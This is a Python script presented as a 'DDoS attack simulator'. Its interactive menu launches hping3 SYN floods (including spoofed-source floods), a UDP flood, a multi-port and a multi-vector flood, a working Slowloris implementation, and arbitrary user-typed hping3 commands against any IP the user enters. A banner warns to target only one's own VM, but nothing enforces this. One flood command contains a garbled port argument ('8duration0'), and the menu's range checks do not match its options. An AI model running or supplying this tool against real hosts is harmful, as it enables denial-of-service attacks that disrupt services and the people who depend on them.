"""
DDoS Attack Simulator 
"""

import os
import sys
import time
import socket
import threading
import subprocess
import signal
from datetime import datetime

class DDoSSimulator:
    def __init__(self, target_ip="192.168.56.101"):
        self.target_ip = target_ip
        self.running = False
        self.attack_processes = []
        
    def print_banner(self):
        """Display the attack options"""
        print("\n" + "="*60)
        print("   DDoS ATTACK SIMULATOR ")
        print("="*60)
        print(f"Target IP: {self.target_ip}")
        print(f"Default Duration: 2 minutes (120 seconds)")
        print("="*60)
        print("\nAvailable Attacks:")
        print("1. SYN Flood (hping3 - single source to port 80)")
        print("2. SYN Flood (hping3 - random spoofed sources to port 80)")
        print("3. Multi-Port SYN Flood (ports 80,443,22)")
        print("4. UDP Flood (DNS port 53)")
        print("5. Slowloris (HTTP resource exhaustion)")
        print("6. Multi-Vector Attack (Combined SYN+UDP) port 80 & 53")
        print("7. Custom hping3 command")
        print("0. EXIT")
        print("-"*60)
    
    def get_duration(self):
        """Get attack duration from user"""
        try:
            duration = input("\nEnter attack duration in seconds [default: 120]: ").strip()
            if duration == "":
                return 120
            return int(duration)
        except ValueError:
            print("Invalid input, using default 120 seconds")
            return 120
    
    def cleanup(self):
        """Clean up all attack processes"""
        self.running = False
        print("\n[!] Stopping all attacks...")
        
        for process in self.attack_processes:
            try:
                process.terminate()
                process.wait(timeout=5)
            except:
                try:
                    process.kill()
                except:
                    pass
        
        self.attack_processes.clear()
        print("[✓] All attacks stopped")
    
    def run_command_with_timeout(self, cmd, duration):
        """Run a command with timeout"""
        try:
            print(f"[+] Starting: {cmd}")
            process = subprocess.Popen(
                cmd,
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                preexec_fn=os.setsid
            )
            self.attack_processes.append(process)
            
            # Wait for duration or until process ends
            start_time = time.time()
            while time.time() - start_time < duration:
                if process.poll() is not None:
                    break
                time.sleep(0.5)
            
            if process.poll() is None:
                os.killpg(os.getpgid(process.pid), signal.SIGTERM)
                process.wait()
            
            return True
            
        except Exception as e:
            print(f"[!] Error: {e}")
            return False
    
    def attack_syn_flood_single(self, duration):
        """SYN Flood from single source IP"""
        cmd = f"sudo hping3 -S --flood -V -p 80 {self.target_ip}"
        return self.run_command_with_timeout(cmd, duration)
    
    def attack_syn_flood_spoofed(self, duration):
        """SYN Flood with spoofed source IPs"""
        cmd = f"sudo hping3 -S --flood --rand-source -p 8duration0 {self.target_ip}"
        return self.run_command_with_timeout(cmd, duration)
    
    def attack_multi_port_syn(self, duration):
        """SYN Flood on multiple ports simultaneously"""
        print("[+] Starting multi-port SYN flood...")
        
        ports = [80, 443, 22]  # HTTP, HTTPS, SSH
        threads = []
        
        def flood_port(port):
            cmd = f"sudo hping3 -S --flood -p {port} {self.target_ip}"
            self.run_command_with_timeout(cmd, duration)
        
        for port in ports:
            thread = threading.Thread(target=flood_port, args=(port,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
            print(f"  -> Flooding port {port}")
            time.sleep(0.5)  # Stagger starts
        
        # Wait for duration
        time.sleep(duration)
        return True
    
    def attack_udp_flood(self, duration):
        """UDP Flood on DNS port"""
        cmd = f"sudo hping3 --udp --flood -p 53 {self.target_ip}"
        return self.run_command_with_timeout(cmd, duration)
    
    def attack_slowloris(self, duration):
        """Slowloris HTTP resource exhaustion attack"""
        print("[+] Starting Slowloris attack...")
        
        target_port = 80
        sockets_list = []
        headers = [
            "User-Agent: Mozilla/5.0",
            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language: en-US,en;q=0.5",
            "Accept-Encoding: gzip, deflate",
            "DNT: 1",
            "Connection: keep-alive",
            "Upgrade-Insecure-Requests: 1"
        ]
        
        try:
            # Create initial connections
            for i in range(150):  # Reduced for safety
                try:
                    if not self.running:
                        break
                        
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((self.target_ip, target_port))
                    
                    # Send partial request
                    s.send(f"GET /?{i} HTTP/1.1\r\n".encode())
                    for header in headers:
                        s.send(f"{header}\r\n".encode())
                    
                    sockets_list.append(s)
                    if i % 25 == 0:
                        print(f"  -> Created {i+1} connections")
                        
                except socket.error:
                    break
                time.sleep(0.05)
            
            print(f"[+] Created {len(sockets_list)} connections")
            print(f"[+] Keeping connections alive for {duration} seconds...")
            
            # Keep connections alive
            start_time = time.time()
            keepalive_count = 0
            
            while time.time() - start_time < duration and self.running:
                dead_sockets = []
                
                for s in sockets_list:
                    try:
                        # Send keep-alive headers
                        s.send(f"X-{keepalive_count}: {keepalive_count}\r\n".encode())
                    except socket.error:
                        dead_sockets.append(s)
                
                # Remove dead sockets
                for s in dead_sockets:
                    sockets_list.remove(s)
                    s.close()
                
                # Try to create new connections to replace dead ones
                while len(sockets_list) < 100 and self.running:
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(4)
                        s.connect((self.target_ip, target_port))
                        s.send("GET / HTTP/1.1\r\n".encode())
                        sockets_list.append(s)
                    except:
                        break
                
                keepalive_count += 1
                if keepalive_count % 10 == 0:
                    print(f"  -> Active connections: {len(sockets_list)}")
                
                time.sleep(15)  # Slowloris characteristic delay
            
        except KeyboardInterrupt:
            pass
        finally:
            # Cleanup
            print("[+] Closing all connections...")
            for s in sockets_list:
                try:
                    s.close()
                except:
                    pass
        
        return True
      
    def attack_multi_vector(self, duration):
        """Combined SYN and UDP flood"""
        print("[+] Starting multi-vector attack (SYN + UDP)...")
        
        def run_syn():
            cmd = f"sudo hping3 -S --flood -p 80 {self.target_ip}"
            self.run_command_with_timeout(cmd, duration)
        
        def run_udp():
            cmd = f"sudo hping3 --udp --flood -p 53 {self.target_ip}"
            self.run_command_with_timeout(cmd, duration)
        
        # Start both attacks
        syn_thread = threading.Thread(target=run_syn)
        udp_thread = threading.Thread(target=run_udp)
        
        syn_thread.daemon = True
        udp_thread.daemon = True
        
        syn_thread.start()
        time.sleep(1)  # Stagger
        udp_thread.start()
        
        # Wait for duration
        time.sleep(duration)
        return True
    
    def attack_custom(self, duration):
        """Run custom hping3 command"""
        print("\nCustom hping3 attack")
        print("Example: sudo hping3 -S --flood -p 80 --count 1000 10.0.2.15")
        
        custom_cmd = input("Enter your hping3 command: ").strip()
        
        if not custom_cmd.startswith("sudo hping3"):
            print("[!] Command should start with 'sudo hping3'")
            response = input("Continue anyway? (y/N): ").lower()
            if response != 'y':
                return False
        
        print(f"[+] Running custom command: {custom_cmd}")
        return self.run_command_with_timeout(custom_cmd, duration)
    
    def run_monitoring(self, duration):
        """Run monitoring commands in parallel"""
        monitor_thread = threading.Thread(target=self._monitor_attack, args=(duration,))
        monitor_thread.daemon = True
        monitor_thread.start()
    
    def _monitor_attack(self, duration):
        """Monitor attack progress"""
        print("\n[+] Attack Monitoring Started")
        print("[+] Press Ctrl+C to stop attack early")
        print("-" * 40)
        
        start_time = time.time()
        end_time = start_time + duration
        
        while time.time() < end_time and self.running:
            elapsed = int(time.time() - start_time)
            remaining = int(end_time - time.time())
            
            # Update every 5 seconds
            if elapsed % 5 == 0:
                print(f"\r[⏱] Time: {elapsed}s / {duration}s | Remaining: {remaining}s", 
                      end="", flush=True)
            
            time.sleep(1)
        
        print(f"\n[✓] Attack completed after {duration} seconds")
    
    def start_attack(self, choice, duration=120):
        """Start selected attack"""
        self.running = True
        
        print(f"\n[!] STARTING ATTACK #{choice}")
        print(f"[!] Target: {self.target_ip}")
        print(f"[!] Duration: {duration} seconds")
        print(f"[!] Start Time: {datetime.now().strftime('%H:%M:%S')}")
        print("-" * 60)
        
        # Start monitoring in background
        self.run_monitoring(duration)
        
        # Start selected attack
        attack_methods = {
            1: self.attack_syn_flood_single,
            2: self.attack_syn_flood_spoofed,
            3: self.attack_multi_port_syn,
            4: self.attack_udp_flood,
            5: self.attack_slowloris,
            6: self.attack_multi_vector,
            7: self.attack_custom
        }
        
        if choice in attack_methods:
            try:
                attack_methods[choice](duration)
            except KeyboardInterrupt:
                print("\n[!] Attack interrupted by user")
            except Exception as e:
                print(f"[!] Attack failed: {e}")
        else:
            print("[!] Invalid choice")
        
        self.cleanup()
    
    def main_menu(self):
        """Main interactive menu"""
        while True:
            self.print_banner()
            
            try:
                choice = input("\nSelect attack type (0-7): ").strip()
                
                if choice == '0':
                    print("\n[✓] Exiting. Clean up complete.")
                    break
                
                choice = int(choice)
                
                if 1 <= choice <= 8:
                    duration = self.get_duration()
                    
                    # Safety warning
                    print(f"\n{'!'*60}")
                    print("WARNING: This will launch a DDoS simulation")
                    print(f"Target: {self.target_ip}")
                    print(f"Duration: {duration} seconds")
                    print("ONLY continue if this is your own isolated VM!")
                    print("Press Enter to continue or Ctrl+C to cancel...")
                    print('!'*60)
                    
                    try:
                        input()
                    except KeyboardInterrupt:
                        print("\n[!] Cancelled by user")
                        continue
                    
                    # Run attack
                    self.start_attack(choice, duration)
                    
                    # Ask if user wants to run another attack
                    again = input("\nRun another attack? (y/N): ").lower()
                    if again != 'y':
                        print("\n[✓] Exiting. Clean up complete.")
                        break
                else:
                    print("[!] Invalid choice. Please select 1-9.")
                    
            except ValueError:
                print("[!] Please enter a number")
            except KeyboardInterrupt:
                print("\n\n[!] Exiting program")
                self.cleanup()
                break

def check_root():
    """Check if running as root (required for hping3)"""
    if os.geteuid() != 0:
        print("[!] This script requires root privileges for hping3 commands")
        print("[!] Please run with: sudo python3 ddos_simulator.py")
        return False
    return True

def main():
    """Main function"""
    print("\n" + "="*60)
    print("DDoS ATTACK SIMULATOR")
    print("="*60)
   
    
    # Check for root privileges
    if not check_root():
        sys.exit(1)
    
    # Get target IP
    default_target = "192.168.56.101" # vm ip
    target = input(f"\nEnter target IP [default: {default_target}]: ").strip()
    if not target:
        target = default_target
    
    # Create and run simulator
    simulator = DDoSSimulator(target)
    
    try:
        simulator.main_menu()
    except Exception as e:
        print(f"[!] Fatal error: {e}")
        simulator.cleanup()

if __name__ == "__main__":
    # Set up signal handler for clean exit
    def signal_handler(sig, frame):
        print("\n[!] Interrupt received, cleaning up...")
        sys.exit(0)
    
    signal.signal(signal.SIGINT, signal_handler)
    main()